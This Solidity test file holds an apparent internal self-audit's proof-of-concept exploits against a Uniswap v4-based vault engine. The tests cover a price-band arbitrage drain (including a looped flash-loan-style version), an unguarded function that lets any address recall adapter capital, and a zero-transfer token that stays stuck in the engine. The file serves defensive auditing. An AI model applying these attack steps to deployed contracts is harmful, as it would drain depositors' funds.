// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

// 2026-12 self-audit (area: contracts-engine) proof-of-concept tests. Testnet-only research; no broadcasts.
// Run: forge test --match-path 'contracts-v4/test/self-audit-2026-12/Engine*' -vv

import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {PoolManager} from "@uniswap/v4-core/src/PoolManager.sol";
import {IPoolManager} from "@uniswap/v4-core/src/interfaces/IPoolManager.sol";
import {IHooks} from "@uniswap/v4-core/src/interfaces/IHooks.sol";
import {PoolKey} from "@uniswap/v4-core/src/types/PoolKey.sol";
import {Currency} from "@uniswap/v4-core/src/types/Currency.sol";
import {PoolModifyLiquidityTest} from "@uniswap/v4-core/src/test/PoolModifyLiquidityTest.sol";
import {ModifyLiquidityParams} from "@uniswap/v4-core/src/types/PoolOperation.sol";
import {Test} from "forge-std/Test.sol";

import {MarketEngineFixture, MarketEngineCoreHarness} from "../market-engine/MarketEngineCore.t.sol";
import {EngineTestAdapter, EngineTestMark, EngineTestToken} from "../market-engine/MarketEngineTestMocks.sol";
import {MintwareMarketEngineCore} from "../../src/vaults/MintwareMarketEngineCore.sol";
import {MintwareMarketLifecycleModule} from "../../src/vaults/MintwareMarketLifecycleModule.sol";
import {MintwareMarketPolicy} from "../../src/vaults/MintwareMarketPolicy.sol";

contract EngineMarkBandArbitragePoC is MarketEngineFixture {
    address mallory = makeAddr("mallory");

    function _spotValue(uint256 a0, uint256 a1) internal pure returns (uint256) {
        // Fixture pool is initialised at sqrtPrice 1:1 and is not traded in these tests.
        return a0 + a1;
    }

    /// ENGINE-01: one deposit→withdraw round trip, mark 4% above an untouched 1:1 pool spot (inside the 5% band).
    function test_ENGINE01_singleRoundTripProfitsAtHoldersExpense() public {
        _deposit(alice, 100e18, 100e18);
        _deployBand();
        mark.set(1.04e18, uint64(block.timestamp)); // accepted: |1.00 - 1.04| <= 5% of 1.04

        token1.mint(mallory, 100e18);
        vm.startPrank(mallory);
        token1.approve(address(engine), type(uint256).max);
        uint256 s = engine.deposit(0, 100e18, 1);
        (, uint256 out0, uint256 out1) = engine.withdraw(s, mallory, 0, 0);
        vm.stopPrank();

        uint256 outValue = _spotValue(out0, out1);
        emit log_named_decimal_uint("mallory in  (spot value)", 100e18, 18);
        emit log_named_decimal_uint("mallory out (spot value)", outValue, 18);
        assertGt(outValue, 101e18, "round trip returns > 1% more spot value than was put in");

        // Alice exits: her claim is now worth less than the 200 units of spot value she supplied.
        uint256 aliceShares = engine.balanceOf(alice);
        vm.prank(alice);
        (, uint256 a0, uint256 a1) = engine.withdraw(aliceShares, alice, 0, 0);
        emit log_named_decimal_uint("alice out (spot value)", _spotValue(a0, a1), 18);
        assertLt(_spotValue(a0, a1), 199e18, "existing holder lost > 0.5% of spot value");
    }

    /// ENGINE-01: repeated atomically (e.g. inside one flash-loan transaction) the drain compounds.
    function test_ENGINE01_repeatedRoundTripsDrainHolders() public {
        _deposit(alice, 100e18, 100e18);
        _deployBand();
        mark.set(1.049e18, uint64(block.timestamp));

        token1.mint(mallory, 100e18);
        vm.startPrank(mallory);
        token1.approve(address(engine), type(uint256).max);
        for (uint256 i; i < 20; ++i) {
            uint256 bal = token1.balanceOf(mallory);
            uint256 s = engine.deposit(0, bal, 1);
            engine.withdraw(s, mallory, 0, 0);
            // Mallory's quote leg could be swapped back to token1 in any venue; keep both legs and value at spot.
        }
        vm.stopPrank();
        uint256 profit = _spotValue(token0.balanceOf(mallory), token1.balanceOf(mallory)) - 100e18;
        emit log_named_decimal_uint("mallory profit after 20 loops (spot value)", profit, 18);

        uint256 aliceShares = engine.balanceOf(alice);
        vm.prank(alice);
        (, uint256 a0, uint256 a1) = engine.withdraw(aliceShares, alice, 0, 0);
        emit log_named_decimal_uint("alice exit (spot value, supplied 200)", _spotValue(a0, a1), 18);
        assertGt(profit, 3e18, "attacker extracts > 1.5% of the pool's spot value");
        assertLt(_spotValue(a0, a1), 197e18, "holder loss > 1.5%");
    }
}

contract EngineRecallIdlePoC is MarketEngineFixture {
    /// ENGINE-02: any address can pull every adapter balance back into idle cash, even while paused.
    function test_ENGINE02_strangerCanRecallAllAdapterCapital() public {
        _deposit(alice, 100e18, 100e18);
        assertEq(adapter0.totalAssets(), 100e18);
        assertEq(adapter1.totalAssets(), 100e18);

        engine.pause();
        address stranger = makeAddr("stranger");
        vm.prank(stranger);
        engine.recallIdle(type(uint256).max, type(uint256).max);

        assertEq(adapter0.totalAssets(), 0, "lending/yield position emptied by a non-owner");
        assertEq(adapter1.totalAssets(), 0);
        assertEq(token0.balanceOf(address(engine)), 100e18);
    }
}

/// Token that reverts on zero-value transfers (a known ERC-20 quirk; e.g. some legacy tokens).
contract NoZeroTransferToken is ERC20 {
    constructor(string memory n) ERC20(n, n) {}
    function mint(address to, uint256 a) external { _mint(to, a); }
    function _update(address from, address to, uint256 amount) internal override {
        if (from != address(0) && to != address(0)) require(amount != 0, "zero transfer");
        super._update(from, to, amount);
    }
}

contract EngineZeroTransferTokenPoC is Test {
    PoolManager pm;
    MintwareMarketPolicy marketPolicy;
    EngineTestToken quote;
    NoZeroTransferToken quirky;
    EngineTestMark mark;
    EngineTestAdapter adapter0;
    EngineTestAdapter adapter1;
    MarketEngineCoreHarness engine;
    address alice = makeAddr("alice");

    function setUp() public {
        marketPolicy = new MintwareMarketPolicy(address(this));
        pm = new PoolManager(address(this));
        quote = new EngineTestToken("Q", "Q", 18);
        quirky = new NoZeroTransferToken("X");
        (address t0, address t1) = address(quote) < address(quirky)
            ? (address(quote), address(quirky)) : (address(quirky), address(quote));
        PoolKey memory key = PoolKey(Currency.wrap(t0), Currency.wrap(t1), 3000, 60, IHooks(address(0)));
        pm.initialize(key, 79228162514264337593543950336);
        mark = new EngineTestMark(address(quirky), address(quote));
        MintwareMarketLifecycleModule module = new MintwareMarketLifecycleModule();
        MintwareMarketEngineCore.MarketConfig memory c;
        c.poolManager = address(pm); c.poolKey = key; c.quoteAsset = address(quote); c.nonQuoteMark = address(mark);
        c.lifecycleModule = address(module); c.policy = address(marketPolicy); c.initialOwner = address(this);
        c.tickLower = -600; c.tickUpper = 600; c.maxMarkAge = 1 days; c.maxSpotMarkDeviationBps = 500;
        c.minInitialContribution = 1e18; c.principalCap = 1_000_000e18; c.maxPositionBps = 8000;
        c.recenterEdgeTicks = 120; c.maxRecenterTickMove = 600; c.recenterCooldown = 1 hours;
        engine = new MarketEngineCoreHarness(c, address(module).codehash);
        adapter0 = new EngineTestAdapter(IERC20(t0)); adapter1 = new EngineTestAdapter(IERC20(t1));
        adapter0.bind(address(engine)); adapter1.bind(address(engine));
        engine.configureAdapters(address(adapter0), address(adapter1));
        engine.activate();
        quote.mint(alice, 1000e18); quirky.mint(alice, 1000e18);
        vm.startPrank(alice);
        quote.approve(address(engine), type(uint256).max); quirky.approve(address(engine), type(uint256).max);
        vm.stopPrank();
    }

    /// ENGINE-03: the zero-value recipient probe always fails for such a token, so no exit ever delivers it.
    function test_ENGINE03_zeroTransferRevertingLegIsNeverDelivered() public {
        bool quoteIs0 = address(quote) < address(quirky);
        vm.prank(alice);
        engine.deposit(quoteIs0 ? 100e18 : 0, quoteIs0 ? 0 : 100e18, 1); // quote leg
        vm.prank(alice);
        engine.deposit(quoteIs0 ? 0 : 100e18, quoteIs0 ? 100e18 : 0, 1); // quirky leg
        uint256 shares = engine.balanceOf(alice);

        uint256 quirkyBefore = quirky.balanceOf(alice);
        vm.prank(alice);
        (uint256 burned,,) = engine.withdraw(shares, alice, 0, 0);
        assertEq(quirky.balanceOf(alice), quirkyBefore, "quirky leg was not delivered");
        assertLt(burned, shares, "shares retained for the undelivered leg");

        // Every later attempt fails: nothing deliverable remains in the quote leg, quirky leg always probes as frozen.
        uint256 rest = engine.balanceOf(alice);
        assertGt(rest, 0);
        vm.prank(alice);
        vm.expectRevert(MintwareMarketEngineCore.ZeroAmount.selector);
        engine.withdraw(rest, alice, 0, 0);
        emit log_named_decimal_uint("quirky tokens stuck in engine", quirky.balanceOf(address(engine)) + adapterBal(), 18);
    }

    function adapterBal() internal view returns (uint256) {
        return address(quote) < address(quirky) ? adapter1.totalAssets() : adapter0.totalAssets();
    }
}
